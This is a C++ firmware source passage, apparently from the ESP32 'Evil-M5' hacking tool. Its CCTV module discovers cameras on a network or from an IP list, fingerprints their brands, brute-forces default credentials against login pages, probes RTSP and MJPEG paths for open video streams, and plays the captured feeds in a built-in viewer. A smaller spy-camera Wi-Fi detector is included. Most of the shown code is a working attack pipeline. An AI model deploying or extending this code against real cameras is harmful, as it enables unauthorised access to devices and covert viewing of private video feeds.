    const char* eps[] = { "/", "/index.html", "/login", "/admin", "/cgi-bin", "/api", "/config" };
    for (const char* ep : eps) { if (getOk(ip, p, ep)) return true; if (backPressed()) return false; }
    return false;
  }
  bool fingerprintGeneric(IPAddress ip, uint16_t p) {
    const char* eps[] = {
      "/System/configurationFile", "/ISAPI/System/deviceInfo",
      "/cgi-bin/magicBox.cgi?action=getSystemInfo", "/axis-cgi/admin/param.cgi?action=list",
      "/", "/index.html", "/login", "/admin", "/cgi-bin", "/api", "/config"
    };
    for (const char* ep : eps) { if (getOk(ip, p, ep)) return true; if (backPressed()) return false; }
    return false;
  }

  // ---- per-brand fingerprint + CVE (V1 fingerprintCamera) ----
  void fingerprintCamera(Display& d, IPAddress ip, const std::vector<uint16_t>& ports, const String& brand) {
    uiPhase(d, "Fingerprint & CVEs");
    if (brand.length()) uiAppend(d, "Brand: " + brand);
    int cves = countCVEs(brand); if (cves > 0) uiAppend(d, "Known CVEs: " + String(cves), false);
    lookupCVEs(d, brand);
    for (uint16_t p : ports) {
      bool done = false;
      if      (brand == "Hikvision") done = fingerprintHikvision(ip, p);
      else if (brand == "Dahua")     done = fingerprintDahua(ip, p);
      else if (brand == "Axis")      done = fingerprintAxis(ip, p);
      else if (brand == "CP Plus")   done = fingerprintCPPlus(ip, p);
      else                           done = fingerprintGeneric(ip, p);
      if (done) break;
      if (backPressed()) break;
    }
  }

  // ---- login pages (V1 findLoginPages) ----
  void findLoginPages(Display& d, IPAddress ip, const std::vector<uint16_t>& ports) {
    uiPhase(d, "Finding login pages");
    int found = 0;
    for (uint16_t p : ports) {
      if (!isHttpLikePort(p)) continue;
      for (size_t k = 0; k < cctv_detail::NB_CAMERA_PATHS; ++k) {
        const char* path = cctv_detail::cameraPaths[k];
        HTTPClient http; WiFiClient cli; WiFiClientSecure tls;
        String url = String(protoFromPort(p)) + "://" + ip.toString() + ":" + String(p) + path;
        httpBeginAuto(http, cli, tls, url); http.setTimeout(2000);
        int code = http.sendRequest("HEAD"); http.end();
        if (code == 200) {
          uiAppend(d, String(url) + " (HTTP:" + code + ")");
          ++found;
          String pth(path); bool dup = false; for (auto& s : loginCandidates_) if (s == pth) { dup = true; break; }
          if (!dup) loginCandidates_.push_back(pth);
        }
        if (backPressed()) { uiAppend(d, "Login pages: " + String(found)); return; }
      }
    }
    uiAppend(d, "Login pages: " + String(found));
  }

  // ---- default credential brute (V1 testDefaultCreds) ----
  void testDefaultCreds(Display& d, IPAddress ip, const std::vector<uint16_t>& ports) {
    uiPhase(d, "Default passwords");
    if (!storage().exists(CREDS_FILE)) { uiAppend(d, "[x] credentials.txt missing"); return; }

    static const char* DEFAULT_EP[] = { "/", "/login", "/admin", "/cgi-bin/login", "/index.html" };
    std::vector<String> paths;
    if (loginCandidates_.empty()) for (auto ep : DEFAULT_EP) paths.emplace_back(ep);
    else paths = loginCandidates_;

    // preflight: mark which (port,path) need auth
    std::vector<std::vector<bool>> skip(ports.size(), std::vector<bool>(paths.size(), false));
    for (size_t pi = 0; pi < ports.size(); ++pi) {
      uint16_t port = ports[pi]; if (!isHttpLikePort(port)) continue;
      for (size_t i = 0; i < paths.size(); ++i) {
        String url = String(protoFromPort(port)) + "://" + ip.toString() + ":" + String(port) + paths[i];
        HTTPClient http; WiFiClient cli; WiFiClientSecure tls;
        const char* hk[] = {"WWW-Authenticate"}; http.collectHeaders(hk, 1);
        httpBeginAuto(http, cli, tls, url);
        int code = http.GET(); String www = http.header("WWW-Authenticate"); http.end();
        bool needsAuth = (code == 401 || code == 403 || www.length() > 0);
        if (!needsAuth) skip[pi][i] = true;
      }
    }

    // brute from the seed file
    fs::File f = storage().open(CREDS_FILE, "r", false);
    if (!f) { uiAppend(d, "[x] Cannot open credentials.txt"); return; }
    bool success = false;
    while (f.available()) {
      String line = f.readStringUntil('\n'); line.trim();
      int hash = line.indexOf('#'); if (hash >= 0) line = line.substring(0, hash); line.trim();
      if (!line.length()) continue;
      int sep = -1; for (int i = 0; i < (int)line.length(); i++) { char c = line[i]; if (c == ':' || c == ';' || c == ',' || c == '\t' || c == ' ') { sep = i; break; } }
      if (sep < 0) continue;
      String user = line.substring(0, sep); String pass = line.substring(sep + 1); pass.trim();

      for (size_t pi = 0; pi < ports.size(); ++pi) {
        uint16_t port = ports[pi]; if (!isHttpLikePort(port)) continue;
        for (size_t i = 0; i < paths.size(); ++i) {
          if (skip[pi][i]) continue;
          String url = String(protoFromPort(port)) + "://" + ip.toString() + ":" + String(port) + paths[i];
          HTTPClient http; WiFiClient cli; WiFiClientSecure tls;
          httpBeginAuto(http, cli, tls, url);
          http.setAuthorization(user.c_str(), pass.c_str());
          int code = http.GET(); http.end();
          if (code == 200) {
            uiAppend(d, "Default creds: FOUND");
            uiReportOnly(url + "  " + user + ":" + pass);
            success = true; f.close(); return;
          }
          if (backPressed()) { uiAppend(d, "Default creds: aborted"); f.close(); return; }
        }
      }
    }
    f.close();
    if (!success) uiAppend(d, "[x] No password found");
  }

  // ---- RTSP OPTIONS/DESCRIBE helpers (V1) ----
  bool rtspServicePresent(IPAddress ip, uint16_t port) {
    WiFiClient c; if (!c.connect(ip, port, 1000)) return false;
    c.printf("OPTIONS * RTSP/1.0\r\nCSeq: 1\r\nUser-Agent: Evil-M5\r\n\r\n");
    uint32_t t0 = millis(); String status;
    while (!c.available() && millis() - t0 < 1500) delay(10);
    if (c.available()) status = c.readStringUntil('\n');
    c.stop();
    return status.startsWith("RTSP/1.0 200");
  }
  bool rtspDescribe(IPAddress ip, uint16_t port, const char* path, int& codeOut, bool& sdpOut) {
    sdpOut = false; codeOut = -1;
    WiFiClient c; if (!c.connect(ip, port, 1000)) return false;
    String url = "rtsp://" + ip.toString() + ":" + String(port) + String(path);
    c.printf("DESCRIBE %s RTSP/1.0\r\nCSeq: 2\r\nUser-Agent: Evil-M5\r\nAccept: application/sdp\r\n\r\n", url.c_str());
    uint32_t t0 = millis(); String status;
    while (!c.available() && millis() - t0 < 1500) delay(10);
    if (!c.available()) { c.stop(); return false; }
    status = c.readStringUntil('\n'); status.trim();
    if (status.startsWith("RTSP/1.0 ")) { int sp = status.indexOf(' '); int sp2 = status.indexOf(' ', sp + 1); if (sp >= 0 && sp2 > sp) codeOut = status.substring(sp + 1, sp2).toInt(); }
    String line, ct;
    while (c.connected() || c.available()) {
      if (!c.available()) { if (millis() - t0 > 1500) break; delay(5); continue; }
      line = c.readStringUntil('\n'); line.trim(); if (!line.length()) break;
      String low = line; low.toLowerCase(); if (low.startsWith("content-type:")) ct = low;
    }
    String body; t0 = millis();
    while (millis() - t0 < 600 && body.length() < 2048) { while (c.available() && body.length() < 2048) body += (char)c.read(); delay(4); }
    c.stop();
    bool headerSdp = ct.indexOf("application/sdp") >= 0;
    bool looksSdp = body.indexOf("v=0") >= 0 && body.indexOf("m=video") >= 0;
    if (headerSdp && looksSdp) sdpOut = true;
    return codeOut > 0;
  }

  // V1 makeRandomInvalidRtspPath: "/A1B2C3D4" style invalid path (anti false-positive).
  static String makeRandomInvalidRtspPath() {
    uint32_t r = (uint32_t)(millis() ^ esp_random());
    char buf[16]; snprintf(buf, sizeof(buf), "/%08lx", (unsigned long)r);
    return String(buf);
  }

  void appendLive(IPAddress ip, uint16_t port, const char* path) {
    String url = "http://" + ip.toString() + ":" + String(port) + path;
    String existing; storage().readText(LIVE_FILE, existing, 65536);
    if (existing.indexOf(url) >= 0) return;
    storage().appendLine(LIVE_FILE, ip.toString() + " | " + url);
  }

  // ---- stream detection (V1 detectStreams) ----
  void detectStreams(Display& d, IPAddress ip, const std::vector<uint16_t>& ports) {
    uiPhase(d, "Checking streams");
    int httpOk = 0, rtmpOk = 0;
    std::vector<String> rtspFound, rtspProtected;
    // 1) RTSP: OPTIONS * then DESCRIBE (with random-path anti false-positive)
    for (uint16_t p : ports) {
      if (!isRtspPort(p)) continue;
      if (rtspServicePresent(ip, p)) {
        uiAppend(d, "[RTSP] service: " + ip.toString() + ":" + String(p));
        bool skipKnown = false;
        // Anti false-positive: probe a random invalid path first.
        String garbage = makeRandomInvalidRtspPath();
        int gc = -1; bool gsdp = false;
        if (rtspDescribe(ip, p, garbage.c_str(), gc, gsdp) && gc == 200 && gsdp) {
          uiAppend(d, "rtsp://" + ip.toString() + ":" + String(p) + garbage + " (200)");
          String genericRtsp = "rtsp://" + ip.toString() + ":" + String(p) + "/";
          bool already = false; for (auto& u : rtspFound) if (u == genericRtsp) { already = true; break; }
          if (!already) {
            rtspFound.push_back(genericRtsp);
            uiAppend(d, "rtsp://" + ip.toString() + ":" + String(p) + "/ -> 200 !");
            rtspFound.push_back("rtsp://" + ip.toString() + ":" + String(p) + "/");
          }
          if (scanFromSD_) {
            skipKnown = true;   // SD mode: auto-skip known paths, no popup
          } else {
            bool go = confirmPopup(d, "Random path returned 200\nFalse positive likely\nContinue crawling?");
            if (!go) { uiRefresh(d); skipKnown = true; }
          }
        }
        if (!skipKnown) {
          for (size_t k = 0; k < cctv_detail::NB_RTSP_PATHS; ++k) {
            int code = -1; bool sdp = false;
            if (!rtspDescribe(ip, p, cctv_detail::rtspPaths[k], code, sdp)) continue;
            if (code == 200 && sdp) {
              uiAppend(d, "rtsp://" + ip.toString() + ":" + String(p) + cctv_detail::rtspPaths[k] + " -> 200");
              rtspFound.push_back("rtsp://" + ip.toString() + ":" + String(p) + String(cctv_detail::rtspPaths[k]));
            } else if (code == 401) {
              uiAppend(d, ip.toString() + ":" + String(p) + cctv_detail::rtspPaths[k] + " -> 401 (auth required)");
              rtspProtected.push_back("rtsp://" + ip.toString() + ":" + String(p) + String(cctv_detail::rtspPaths[k]) + "  [401]");
            }
            if (backPressed()) return;
          }
        }
      }
      if (backPressed()) return;
    }
    // 2) HTTP MJPEG / snapshot (V1 probes ALL open ports, no http-like filter)
    for (uint16_t p : ports) {
      for (size_t k = 0; k < cctv_detail::NB_HTTP_STREAM_PATHS; ++k) {
        const char* path = cctv_detail::httpStreamPaths[k];
        HTTPClient http; WiFiClient cli; WiFiClientSecure tls;
        String url = String(protoFromPort(p)) + "://" + ip.toString() + ":" + String(p) + path;
        httpBeginAuto(http, cli, tls, url);
        const char* hk[] = {"Content-Type"}; http.collectHeaders(hk, 1);
        http.addHeader("Accept", "multipart/x-mixed-replace,image/jpeg,*/*");
        int code = http.sendRequest("GET");
        if (code == 200) {
          String ct = http.header("Content-Type");
          if (ct.length() == 0) {
            // Fallback: recover Content-Type from the raw TCP headers.
            WiFiClient* s = http.getStreamPtr();
            if (s) {
              s->setTimeout(1000);
              String raw;
              while (s->connected() && raw.length() < 1024) { String line = s->readStringUntil('\n'); if (line == "\r" || line.length() == 0) break; raw += line; raw += '\n'; }
              int pos = raw.indexOf("Content-Type:"); if (pos < 0) pos = raw.indexOf("content-type:");
              if (pos >= 0) { int eol = raw.indexOf('\n', pos); ct = raw.substring(pos + 13, eol); ct.trim(); }
            }
          }
          String lct = ct; lct.toLowerCase();
          bool looksVideo = false;
          for (size_t i = 0; i < cctv_detail::NB_CT; i++) if (lct.indexOf(cctv_detail::camContentTypes[i]) >= 0) { looksVideo = true; break; }
          // Plan B: no/invalid Content-Type -> detect multipart boundary in body.
          if (!looksVideo) {
            WiFiClient* s = http.getStreamPtr();
            if (s) {
              uint32_t t0 = millis(); String firstKB;
              while (s->available() == 0 && (millis() - t0) < 1000) delay(10);
              while (s->available() && firstKB.length() < 2048) firstKB += (char)s->read();
              if (firstKB.startsWith("--") && firstKB.indexOf("Content-Type:") > 0) {
                looksVideo = true; if (ct.length() == 0) ct = "multipart/x-mixed-replace (inferred)";
              }
            }
          }
          if (looksVideo) { appendLive(ip, p, path); uiReportOnly("[STREAM] " + url + " (" + ct + ")"); httpOk++; }
        } else if (code == 400) {
          uiReportOnly("[400] " + url);
          http.end();
          d.fillRect(0, 0, d.width(), lay::px(d, 10), color::Black);
          d.setText(color::Red, color::Black, lay::body(d)); d.text(lay::px(d, 2), 0, "400 Bad Request"); d.flush();
          delay(1000);
          return;
        }
        http.end();
        if (backPressed()) return;
      }
    }
    // 3) RTMP indicative
    for (uint16_t p : ports) if (p >= 1935 && p <= 1939) if (isPortOpen(ip, p, 250)) rtmpOk++;
    // Concise UI summary
    uiAppend(d, "Streams: RTSP " + String((unsigned)rtspFound.size()) + "  HTTP " + String(httpOk) + "  RTMP " + String(rtmpOk));
    // SD report sections
    if (!rtspFound.empty()) { uiReportOnly("RTSP accessible paths:"); for (auto& u : rtspFound) uiReportOnly("  - " + u); }
    else uiReportOnly("RTSP accessible paths: none");
    if (!rtspProtected.empty()) { uiReportOnly("RTSP protected (auth required):"); for (auto& u : rtspProtected) uiReportOnly("  - " + u); }
  }

  // ---- full per-host pipeline (V1 processCCTVHost) ----
  void processHost(Display& d, const IPAddress& ip) {
    uiBeginHost(d, ip);
    // OSINT / GeoIP (public IPs only)
    uiPhase(d, "OSINT / GeoIP");
    showIpInfo(d, ip.toString());
    auto open = scanCameraPorts(d, ip);
    if (open.empty()) { uiAppend(d, "No camera ports open"); saveReport(); return; }
    String brand;
    if (!isCamera(d, ip, open, brand)) uiAppend(d, "Heuristics: not a camera?", false);
    uiAppend(d, "Target " + ip.toString() + " -> " + (brand.length() ? brand : "(unknown)"), false);
    fingerprintCamera(d, ip, open, brand);
    findLoginPages(d, ip, open);
    testDefaultCreds(d, ip, open);
    detectStreams(d, ip, open);
    saveReport();
  }

  void saveReport() {
    storage().appendLine(SCAN_FILE, "----------------------------------------------------------------");
    storage().appendLine(SCAN_FILE, "Target: " + curIp_.toString());
    // report_ may hold several lines; append as-is
    int start = 0;
    while (start < (int)report_.length()) {
      int nl = report_.indexOf('\n', start);
      String line = nl < 0 ? report_.substring(start) : report_.substring(start, nl);
      if (line.length()) storage().appendLine(SCAN_FILE, line);
      if (nl < 0) break; start = nl + 1;
    }
  }

  // ---- IP entry ----
  bool promptIPv4(Display& d, IPAddress& out) {
    String s; Input* in = board().input; bool dirty = true;
    in->setTextMode(true);   // del erases here ('\b'); the global del=back-to-menu is suppressed in text mode
    for (;;) {
      if (dirty) {
        d.clear(color::Black); d.setText(theme().menuTextUnfoc, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 10), d.width() < 240 ? "Entrer IP :" : "Entrer IP (ex: 8.8.8.8)");
        d.setText(color::White, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 40), ("> " + s + "_").c_str());
        d.setText(color::DarkGray, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 12), "ENTER=ok  BACK=cancel");
        d.flush(); dirty = false;
      }
      in->update();
      char c = in->nextChar();
      if (c == '\b') { if (s.length()) { s.remove(s.length() - 1); dirty = true; } continue; }
      if ((c >= '0' && c <= '9') || c == '.') { s += c; dirty = true; continue; }
      Nav n = in->next();
      if (n == Nav::SELECT) { if (out.fromString(s)) { in->setTextMode(false); return true; } msg(d, "IP Adress invalid.", nullptr, color::Red); delay(1200); dirty = true; }
      if (n == Nav::BACK) { in->setTextMode(false); return false; }
      delay(8);
    }
  }

  bool wifiReady(Display& d) {
    // Bring STA up from the saved creds if it isn't already, then wait (abortable)
    // so a down link shows "Not connected..." cleanly instead of blocking the
    // stream connect for 8s per attempt (what looked like a freeze).
    if (WiFi.status() != WL_CONNECTED) {
      String s = storage().cfgStr("wifi_ssid", ""), p = storage().cfgStr("wifi_pass", "");
      if (s.length()) {
        wifiJoin(s.c_str(), p.c_str());
        msg(d, "Connecting WiFi...", s.c_str(), color::Yellow);
      } else { msg(d, "Not connected...", "Set wifi_ssid first", color::Red); delay(1200); return false; }
    }
    uint32_t t0 = millis();
    while (WiFi.status() != WL_CONNECTED && millis() - t0 < 12000) {
      delay(60);
      if (backPressed()) return false;   // abortable, not a frozen 12s wait
    }
    if (WiFi.status() != WL_CONNECTED) { msg(d, "Not connected...", "check SSID/pwd/range", color::Red); delay(1200); return false; }
    return true;
  }

  // ---- modes ----
  void modeLAN(Display& d) {
    if (!wifiReady(d)) return;
    IPAddress self = WiFi.localIP();
    if (self.toString() == "0.0.0.0") { waitAndReturn(d, "Not connected..."); return; }
    // V1 local_scan_CCTV: ARP sweep over the /24, host count = 254 - subnetMask[3].
    IPAddress mask = WiFi.subnetMask();
    int numHosts = 254 - mask[3];
    if (numHosts < 1 || numHosts > 254) numHosts = 254;
    d.clear(color::Black);
    d.setText(theme().menuTextUnfoc, color::Black, lay::title(d));
    d.text(lay::px(d, 5), d.height() / 2, ("Probing " + String(numHosts) + " hosts with ARP").c_str());
    d.text(lay::px(d, 5), d.height() / 2 + d.fontHeight(), "       please wait...");
    d.flush();
    esp_netif_t* sta = esp_netif_get_handle_from_ifkey("WIFI_STA_DEF");
    struct netif* nif = sta ? (struct netif*)esp_netif_get_netif_impl(sta) : nullptr;
    std::vector<IPAddress> hosts;
    if (nif) {
      uint8_t a = self[0], b = self[1], c = self[2];
      for (int i = 1; i <= numHosts; i++) { arpsweep::request(nif, a, b, c, i); delay(10); if (backPressed()) break; }
      for (int i = 1; i <= numHosts; i++) { if (arpsweep::resolved(nif, a, b, c, i)) hosts.push_back(IPAddress(a, b, c, i)); if (backPressed()) break; }
    }
    if (hosts.empty()) { waitAndReturn(d, "No hosts found."); return; }
    for (auto& ip : hosts) { processHost(d, ip); if (backPressed()) break; }
    waitAndReturn(d, "CCTV scan done");
  }
  void modeSingle(Display& d) {
    if (!wifiReady(d)) return;
    IPAddress target;
    if (!promptIPv4(d, target)) { waitAndReturn(d, "Cancelled"); return; }
    processHost(d, target);
    waitAndReturn(d, "CCTV scan (single) done");
  }
  void modeFromFile(Display& d) {
    if (!wifiReady(d)) return;
    std::vector<IPAddress> list;
    fs::File f = storage().open(IP_FILE, "r", false);
    if (f) { while (f.available()) { String l = f.readStringUntil('\n'); l.trim(); if (!l.length() || l[0] == '#') continue; IPAddress ip; if (ip.fromString(l)) list.push_back(ip); } f.close(); }
    if (list.empty()) { waitAndReturn(d, "No IPs / file missing"); return; }
    scanFromSD_ = true;   // V1 g_scanFromSD: auto-skip RTSP false-positive popups
    for (auto& ip : list) { processHost(d, ip); if (backPressed()) break; }
    scanFromSD_ = false;
    waitAndReturn(d, "CCTV scan (file) done");
  }

  // ---- spycam detector (V1 scanCCTV_SpyDectection) ----
  static void toUpperTrim(String& s) { s.trim(); s.toUpperCase(); }
  static bool looksLikeFdigits(const String& up) {
    if (up.length() < 4 || up[0] != 'F') return false;
    for (int i = 1; i < (int)up.length(); i++) if (!isDigit(up[i])) return false;
    return true;
  }
  // V1 isSpyBySSIDHC: returns the reason tag (SSID_MATCH / Fxxxxx / A9_STYLE / NONE).
  String spySsidReason(const String& ssidUp) {
    for (size_t i = 0; i < cctv_detail::NB_SPY_SSID; i++) { if (ssidUp.startsWith(cctv_detail::spySsid[i])) return "SSID_MATCH"; }
    if (looksLikeFdigits(ssidUp)) return "Fxxxxx";
    // A9 style: 6-12 chars, all [0-9A-Z], not already a known prefix / Fxxxxx.
    int L = ssidUp.length();
    if (L >= 6 && L <= 12) {
      bool ok = true;
      for (int i = 0; i < L; i++) { char c = ssidUp[i]; if (!((c >= '0' && c <= '9') || (c >= 'A' && c <= 'Z'))) { ok = false; break; } }
      if (ok) return "A9_STYLE";
    }
    return "NONE";
  }
  bool isSpyByOUI(const String& ouiUp) {
    for (size_t i = 0; i < cctv_detail::NB_SPY_OUI; i++) if (ouiUp == cctv_detail::spyOui[i]) return true; return false;
  }
  static const char* authToText(wifi_auth_mode_t m) {
    switch (m) {
      case WIFI_AUTH_OPEN: return "OPEN";
      case WIFI_AUTH_WEP: return "WEP";
      case WIFI_AUTH_WPA_PSK: return "WPA-PSK";
      case WIFI_AUTH_WPA2_PSK: return "WPA2-PSK";
      case WIFI_AUTH_WPA_WPA2_PSK: return "WPA/WPA2";
      case WIFI_AUTH_WPA3_PSK: return "WPA3-PSK";
      case WIFI_AUTH_WPA2_WPA3_PSK: return "WPA2/WPA3";
      default: return "UNK";
    }
  }
  void modeSpycam(Display& d) {
    WiFi.mode(WIFI_STA); WiFi.disconnect();
    msg(d, "SpyCam Scan...", "Any key: exit", color::Cyan);
    Input* in = board().input;
    uint32_t lastScan = 0;   // V1: first scan fires immediately (millis >> period)
    for (;;) {
      in->update(); if (in->next() != Nav::NONE) break;
      uint32_t now = millis();
      if (now - lastScan < 1500) { delay(20); continue; }   // V1 WIFI_SCAN_PERIOD_MS gate
      lastScan = now;
      int n = WiFi.scanNetworks(false, true);
      for (int i = 0; i < n; i++) {
        String ss = WiFi.SSID(i); if (!ss.length()) ss = "<hidden>";
        int32_t rssi = WiFi.RSSI(i);
        uint8_t* b = WiFi.BSSID(i);
        char bss[18]; snprintf(bss, sizeof bss, "%02X:%02X:%02X:%02X:%02X:%02X", b[0],b[1],b[2],b[3],b[4],b[5]);
        String ssUp = ss; toUpperTrim(ssUp);
        String oui = String(bss).substring(0, 8);
        String reasonSSID = spySsidReason(ssUp);
        bool suspSsid = (reasonSSID != "NONE");
        bool suspOui = isSpyByOUI(oui);
        String reasonOUI = suspOui ? "OUI_MATCH" : "";
        bool real = suspSsid && suspOui;
        bool near = rssi >= -40;
        wifi_auth_mode_t auth = (wifi_auth_mode_t)WiFi.encryptionType(i);
        d.clear(color::Black);
        d.setText(real ? color::Red : theme().menuTextUnfoc, color::Black, lay::title(d));
        int lh = d.fontHeight(); int y = 0; char l[80];
        int sepN = lay::fit(26, (int)d.width() / 6); String sep; for (int k = 0; k < sepN; k++) sep += '_';
        d.text(lay::px(d, 5), y, "Scanning for SpyCam"); y += lh;
        d.text(lay::px(d, 5), y, sep.c_str()); y += lh;
        snprintf(l, sizeof l, "SSID: %.*s", lay::fit(28, (int)d.width() / 6), ss.c_str()); d.text(lay::px(d, 5), y, l); y += lh;
        snprintf(l, sizeof l, "BSSID: %s", bss); d.text(lay::px(d, 5), y, uifit::clampX(d, l, lay::px(d, 5)).c_str()); y += lh;
        snprintf(l, sizeof l, "CH:%d  RSSI:%ddBm", (int)WiFi.channel(i), (int)rssi); d.text(lay::px(d, 5), y, uifit::clampX(d, l, lay::px(d, 5)).c_str()); y += lh;
        snprintf(l, sizeof l, "AUTH: %s", authToText(auth)); d.text(lay::px(d, 5), y, uifit::clampX(d, l, lay::px(d, 5)).c_str()); y += lh;
        snprintf(l, sizeof l, "SpyCam: %s [%s/%s]", real ? (near ? "Probable (NEAR)" : "Probable") : "No", reasonSSID.c_str(), reasonOUI.c_str()); d.text(lay::px(d, 5), y, uifit::clampX(d, l, lay::px(d, 5)).c_str()); y += lh;
        d.text(lay::px(d, 5), y, sep.c_str()); y += lh;
        d.text(lay::px(d, 5), y, d.width() < 240 ? "Bip on detect" : "Bip when SpyCam detected");
        d.flush();
        if (real) boardBeep(1200, 220);
        in->update(); if (in->next() != Nav::NONE) { WiFi.scanDelete(); return; }
      }
      WiFi.scanDelete();
    }
  }

  // ======================================================================
  // MJPEG live viewer (faithful port of V1 runCCTV_MJPEGViewer /
  // mjpegViewerFS_impl, ino:27270-28200). V1 spooled each frame to an SD temp
  // file then M5.Display.drawJpgFile'd it; V2 decodes each frame from a single
  // RAM buffer through the Display facade's drawJpg(buf,len) primitive.
  // ======================================================================
  std::vector<cctv_detail::StreamItem> streams_;
  int selStream_ = 0;
  int selResIdx_ = 0;    // default 160x120: frames fit the adaptive buffer on the fragmented heap (320x240 selectable, dropped if too big)
  // PSRAM boards get the full RES_LIST (up to 1280x720) backed by a large SPIRAM frame buffer;
  // no-PSRAM boards keep only the first RES_COUNT_BASE (160/320) that fit internal RAM.
  int resCount() const { return (board().caps & CAP_PSRAM) ? cctv_detail::RES_COUNT : cctv_detail::RES_COUNT_BASE; }
  int selComp_   = 70;   // V1 default g_sel_comp = 70
  uint32_t oversize_ = 0;   // frames skipped because larger than the RAM frame buffer
  int      zoom_ = 1;       // 'z' in the viewer: 1 (fill) / 2 / 4 / 8, centred
  float    panFx_ = 0, panFy_ = 0;   // d-pad pan while zoomed: fraction -1..+1 of the off-screen margin
  bool jpegScale_ = true;  // fill the viewport (aspect-fit) instead of native-centered; 'f' toggles (native = faster FPS)
  static const int TOPBAR_H = cctv_detail::TOPBAR_H;

  int streamCount() const { return (int)streams_.size(); }

  // ---- URL (V1 parseUrl) ----
  struct MjUrl { String host, path; uint16_t port = 80; bool https = false; };
  static bool mjParseUrl(const String& url, MjUrl& o) {
    o = MjUrl{};
    String u = url;
    if (u.startsWith("https://")) { o.https = true; o.port = 443; u.remove(0, 8); }
    else if (u.startsWith("http://")) { u.remove(0, 7); }
    int slash = u.indexOf('/');
    String hostport = (slash >= 0) ? u.substring(0, slash) : u;
    o.path = (slash >= 0) ? u.substring(slash) : "/";
    int colon = hostport.indexOf(':');
    if (colon >= 0) { o.host = hostport.substring(0, colon); o.port = hostport.substring(colon + 1).toInt(); }
    else o.host = hostport;
    return o.host.length() > 0;
  }
  // V1 buildUrl: append ?resolution=..&compression=..
  static String buildUrl(const cctv_detail::StreamItem& s, const char* res, int comp) {
    String u = s.base;
    u += (u.indexOf('?') < 0) ? "?resolution=" : "&resolution=";
    u += res; u += "&compression="; u += comp;
    return u;
  }
  static String guessNameFromUrl(const String& url) { MjUrl up; return mjParseUrl(url, up) ? up.host : url; }

  // ---- stream list (V1 loadStreamsFromFile: "name | url", | or TAB) ----
  bool loadStreams() {
    streams_.clear();
    storage().forEachLine(LIVE_FILE, [&](const String& raw) {
      String line = raw; line.trim();
      if (!line.length() || line[0] == '#' || line.startsWith("//")) return true;
      int sep = line.indexOf('|'); if (sep < 0) sep = line.indexOf('\t');
      String name, url;
      if (sep >= 0) { name = line.substring(0, sep); name.trim(); url = line.substring(sep + 1); url.trim(); }
      else          { url = line; name = guessNameFromUrl(url); }
      if (!url.startsWith("http://") && !url.startsWith("https://")) return true;
      streams_.push_back({ name, url });
      return true;
    });
    return streamCount() > 0;
  }
  void loadFallback() {
    streams_.clear();
    for (size_t i = 0; i < cctv_detail::NB_FALLBACK; ++i) streams_.push_back(cctv_detail::k_fallback_streams[i]);
  }
  void mjpegSerialList() {   // V1 mjpegSerialList: echo the stream list to serial
    if (streamCount() == 0) { Serial.println(F("[MJPEG] No streams (check CCTV_live.txt)")); return; }
    Serial.println(F("=== MJPEG streams ==="));
    for (int i = 0; i < streamCount(); i++)
      Serial.printf("%d: %s [%s]\n", i, streams_[i].name.c_str(), streams_[i].base.c_str());
  }

  // ---- JPEG SOF size parser over a RAM buffer (V1 getJpegSize, mem variant) ----
  static bool mjJpegSizeMem(const uint8_t* d, size_t len, int& outW, int& outH) {
    if (len < 4 || d[0] != 0xFF || d[1] != 0xD8) return false;
    size_t i = 2;
    while (i + 4 <= len) {
      if (d[i] != 0xFF) { i++; continue; }
      uint8_t marker = d[i + 1]; i += 2;
      if (marker == 0xD8 || marker == 0xD9 || marker == 0x01 || (marker >= 0xD0 && marker <= 0xD7)) continue;
      if (i + 2 > len) break;
      uint16_t seg = ((uint16_t)d[i] << 8) | d[i + 1];
      if (seg < 2) break;
      if ((marker >= 0xC0 && marker <= 0xC3) || (marker >= 0xC5 && marker <= 0xC7) ||
          (marker >= 0xC9 && marker <= 0xCB) || (marker >= 0xCD && marker <= 0xCF)) {
        if (i + 7 > len) break;
        outH = ((int)d[i + 3] << 8) | d[i + 4];
        outW = ((int)d[i + 5] << 8) | d[i + 6];
        return outW > 0 && outH > 0;
      }
      i += seg;
    }
    return false;
  }

  // ---- net read helpers (V1 readLineCCTV / readN) ----
  static int mjReadLine(WiFiClient& c, char* buf, size_t maxlen) {
    // -1 = nothing arrived yet, 0 = an empty line (CRLF). Both used to return 0, so the CRLF that
    // follows every MJPEG part looked like "stream dead" whenever the next frame was not there yet.
    if (!c.available()) { delay(2); if (!c.available()) { buf[0] = 0; return -1; } }
    int n = c.readBytesUntil('\n', buf, maxlen - 1);
    if (n <= 0) { buf[0] = 0; return -1; }
    while (n > 0 && (buf[n - 1] == '\r' || buf[n - 1] == '\n')) n--;
    buf[n] = 0;
    return n;
  }
  static size_t mjReadN(WiFiClient& c, uint8_t* dst, size_t n, uint32_t deadline_ms) {
    size_t got = 0; uint32_t last = millis();
    while (got < n) {
      int r = c.read(dst + got, n - got);
      if (r > 0) { got += r; last = millis(); }
      else { if (millis() - last > deadline_ms) break; delay(1); }
    }
    return got;
  }

  // Viewer nav for this frame (V1 keys -> V2 Nav): BACK=exit, LEFT=prev, RIGHT=next.
  enum MjNav : uint8_t { MJ_NONE = 0, MJ_BACK, MJ_PREV, MJ_NEXT, MJ_PANL, MJ_PANR, MJ_PANU, MJ_PAND };
  // 'z' zoom cycle (x1 fill -> x2 -> x4 -> x1), shared by the physical key and the serial
  // `z`/`zoom` command so zoom behaves identically from either, in any viewer phase.
  void applyZoom(Display& d) {
    zoom_ = (zoom_ >= 4) ? 1 : zoom_ * 2; jpegScale_ = true;
    if (zoom_ == 1) { panFx_ = panFy_ = 0; }   // back to fill: recentre
    char zm[20]; snprintf(zm, sizeof zm, "Zoom x%d %s", zoom_, zoom_ > 1 ? "(d-pad pan)" : "");
    mjStatus(d, zm, color::Yellow);
  }
  MjNav mjPollNav(Display& d) {
    // The viewer blocks the kernel loop, so serve the audit console here too:
    // `shot` (screenshot dump) and `home`/`back` (leave the viewer).
    static String sl;
    while (Serial.available()) {
      char c = (char)Serial.read();
      if (c != '\n' && c != '\r') { if (sl.length() < 32) sl += c; continue; }
      String cmd = sl; sl = ""; cmd.trim();
      if (cmd == "shot") boardScreenshotDump();
      else if (cmd == "home" || cmd == "back") return MJ_BACK;
      // Serial control of the viewer (the kernel loop is blocked here), also drives the audit
      // harness: z = cycle zoom, arrows = pan when zoomed / switch stream at x1.
      else if (cmd == "z" || cmd == "zoom") applyZoom(d);
